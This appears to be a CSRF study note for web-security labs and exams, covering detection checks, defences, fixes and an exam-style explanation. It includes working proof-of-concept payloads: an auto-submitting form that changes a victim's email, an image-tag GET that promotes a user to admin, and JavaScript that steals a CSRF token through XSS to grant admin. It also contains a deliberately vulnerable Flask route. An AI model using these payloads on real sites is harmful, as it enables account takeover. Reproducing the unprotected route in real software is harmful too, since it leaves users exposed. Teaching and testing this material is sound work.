# CSRF — Cross-Site Request Forgery

The browser automatically attaches cookies to requests to a site, even when another site triggers
them. If a state-changing request has **no unpredictable token** and cookies aren't
`SameSite=Lax/Strict`, any page can make the logged-in victim perform it.

## Check
- State-changing request (change password/email/role, transfer, add admin) — any CSRF token field?
  Is it validated (remove it / change it / reuse another user's)?
- Does it work as GET? (`SameSite=Lax` still sends cookies on top-level GET navigations.)
- Cookie attributes: `SameSite=None` or missing on old browsers.

## PoC page (host it, make the bot visit it, or inject via stored XSS)
```html
<form id=f action="http://TARGET/profile/email" method=POST>
  <input name=email value="attacker@x.com">
</form><script>f.submit()</script>
<!-- GET variant -->
<img src="http://TARGET/admin/promote?user=me">
```
Via XSS on the same origin, tokens don't help — read the token first, then post:
```js
fetch('/settings').then(r=>r.text()).then(h=>{let t=h.match(/name="csrf_token" value="([^"]+)/)[1];
 fetch('/settings',{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},
 body:'csrf_token='+t+'&role=admin'})})
```

## Defences (deck)
Synchronizer tokens (random per form), cookie-to-header token, `SameSite=Lax/Strict`, double-submit
cookie; verify `Origin`/`Referer` as extra layer.

Seen in: DVWA "CSRF", bWAPP, Mutillidae CSRF labs.

## Why it happens
The browser **automatically attaches cookies** to requests to a site, even when the request is
started by another site (a form or image on the attacker's page). If a state-changing action
relies only on the cookie, the attacker can make a logged-in victim perform it.
```python
@app.post("/change-email")
@login_required
def change_email(): current_user.email = request.form["email"]    # no CSRF token, no Origin check
```

## Fix
- Anti-CSRF tokens (per session/request, checked server-side) — e.g. Flask-WTF `CSRFProtect`.
- `SameSite=Lax/Strict` cookies; check `Origin`/`Referer`; never change state with GET.
- Re-authenticate for sensitive actions (password/email change).

**Explain it (exam)**: "Cross-site request forgery (CWE-352): the password-change request has no
unpredictable token, so a page we host auto-submits it with the victim's cookies. Fix: CSRF tokens,
SameSite cookies, Origin checks."
